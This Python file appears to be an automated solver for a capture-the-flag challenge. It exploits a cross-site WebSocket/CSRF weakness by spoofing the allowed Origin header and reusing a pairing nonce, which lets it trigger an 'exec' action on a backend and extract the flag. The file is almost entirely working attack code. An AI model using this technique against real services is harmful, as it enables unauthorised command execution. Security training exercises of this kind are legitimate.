import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import urllib.parse

ZONE = 2
ROUTER = "b1-router"
SERVICES = {"b1-im"}


def solve_csrft_websocket(fid, base, call):
    st, ui = call(base)
    info = ui["ui"]
    ctx = ui["context"]
    h = {"Origin": info["allowed_origin"], "X-Challenge-Context": ctx}
    st, r = call(base + "/control", "POST", h,
                 {"nonce": info["pair_nonce"], "action": "connect"})
    bh = r["baseHash"]
    bk = r["backends"][0]
    st, r = call(base + "/control", "POST", h,
                 {"nonce": info["pair_nonce"], "action": "exec",
                  "baseHash": bh, "backend": bk})
    return find_flag(r)


SOLVERS = {"csrft_websocket": solve_csrft_websocket}


def solve(meta):
    for m in sorted([x for x in meta if x["svc"] in SERVICES],
                    key=lambda x: int(x["id"][4:])):
        call = branch_call(ZONE, ROUTER, m["svc"])
        try:
            f = SOLVERS[m["kind"]](m["id"], m["path"], call)
            if f:
                C.RESULTS[m["id"]] = f
        except Exception as exc:
            print("ERR", m["id"], m["svc"], repr(exc))
